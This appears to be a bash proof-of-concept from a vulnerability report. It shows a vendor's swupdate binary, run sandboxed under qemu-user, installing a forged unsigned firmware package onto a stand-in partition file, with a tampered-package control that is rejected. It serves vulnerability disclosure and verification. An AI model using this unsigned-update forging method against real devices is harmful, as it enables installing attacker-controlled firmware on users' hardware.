#!/bin/bash
# B02-08 Level-2 PoC (qemu-user): the vendor, unmodified usr/bin/swupdate (v2016.10.0, ARM)
# installs a hand-built, unsigned .swu. Everything is written inside <workdir>/l2.
# usage: l2_run.sh <workdir> <vendor .swu> [<transcript>]
set -u
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
W=$(cd "$1" && pwd); FW=$2; OUT=${3:-$W/l2/transcript.txt}
L=$W/l2; S=$W/scripts
mkdir -p "$L"
cd "$L"
# $@ are the arguments of swupdate. The sandbox: host read-only, private tmpfs on /tmp
# (swupdate writes /tmp/sw-description), no network; swupdate and its libraries/config are
# the vendor files extracted from the firmware image.
SWU="qemu-arm -L ../extract/rootfs ../extract/rootfs/usr/bin/swupdate"
q() {
  echo "\$ $SWU $*"
  bwrap --ro-bind / / --tmpfs /tmp --dev /dev --proc /proc --unshare-net --chdir "$L" --bind "$L" "$L" -- \
      $SWU "$@" 2>&1
  echo "[exit status $?]"
}
run() { echo "\$ $*"; "$@" 2>&1; echo "[exit status ${PIPESTATUS[0]}]"; }
runsh() { echo "\$ $1"; bash -c "$1" 2>&1; echo "[exit status $?]"; }
rm -rf "$L/swu" "$L/poc.swu" "$L/poc-tampered.swu" "$L/mmcblk1p2" "$L/attacker-rootfs.plain"
{
echo "# B02-08 Level-2 emulation transcript -- $(date -Is) -- host: $(uname -srm) -- $(qemu-arm --version | head -1)"
echo "# vendor binary : usr/bin/swupdate  sha256 $(sha256sum ../extract/rootfs/usr/bin/swupdate | cut -d' ' -f1)"
echo "# vendor package: $(basename "$FW")  sha256 $(sha256sum "$FW" | cut -d' ' -f1)"
echo "# working directory of every command below: report_dir/_work/l2 (paths are relative to it)"
echo
echo "## 1. forge an unsigned .swu in the vendor container format (GNU cpio -H crc = 'SVR4 with CRC', magic 070702)"
run python3 -I ../scripts/l2_make_swu.py swu mmcblk1p2
runsh 'cd swu && printf "%s\n" sw-description attacker-rootfs.ext4.gz | cpio -o -H crc > ../poc.swu'
echo "## the forged sw-description (no sha256 property, no signature anywhere)"
run cat swu/sw-description
echo "## members: vendor package vs forged package"
echo "--- vendor package"
cpio -itv --quiet < "$FW" | sed "s/  */ /g"
echo "--- forged package"
cpio -itv --quiet < poc.swu | sed "s/  */ /g"
echo "## per-member check field carried by the archive itself: the sum of the file bytes (this is all swupdate verifies)"
run python3 -I ../scripts/cpio_list.py "$FW" poc.swu
echo
echo "## 2. stand-in for /dev/mmcblk1p2: a regular file of 8 MiB filled with zeros"
run truncate -s 8M mmcblk1p2
runsh 'ls -la mmcblk1p2; sha256sum mmcblk1p2'
echo
echo "## 3. install with the vendor swupdate -- same flags as check-updates.sh:283 (do_swupdate -v -i <swu> -e stable,copy<altroot>)"
echo "# (each swupdate call runs inside: bwrap --ro-bind / / --tmpfs /tmp --dev /dev --proc /proc --unshare-net --chdir <workdir>/l2 -- qemu-arm ...)"
q -v -i poc.swu -e stable,copy1
echo
echo "## 4. content of the stand-in rootfs partition after the install"
runsh 'n=$(stat -c %s attacker-rootfs.plain); cmp -n "$n" mmcblk1p2 attacker-rootfs.plain && echo "stand-in mmcblk1p2[0:$n] == gunzip(attacker-rootfs.ext4.gz): IDENTICAL (n=$n)"'
runsh 'n=$(stat -c %s attacker-rootfs.plain); echo "sha256 gunzip(attacker-rootfs.ext4.gz)          $(sha256sum < attacker-rootfs.plain | cut -d" " -f1)"; echo "sha256 stand-in mmcblk1p2, first $n B  $(head -c "$n" mmcblk1p2 | sha256sum | cut -d" " -f1)"'
runsh 'xxd -l 176 mmcblk1p2'
echo
echo "## 5. control: one payload byte flipped WITHOUT recomputing the archive check field -> rejected"
run python3 -I ../scripts/l2_tamper.py poc.swu poc-tampered.swu
runsh 'cmp -l poc.swu poc-tampered.swu'
q -v -i poc-tampered.swu -e stable,copy1
echo "# (end of transcript)"
} > "$OUT" 2>&1
cat "$OUT"
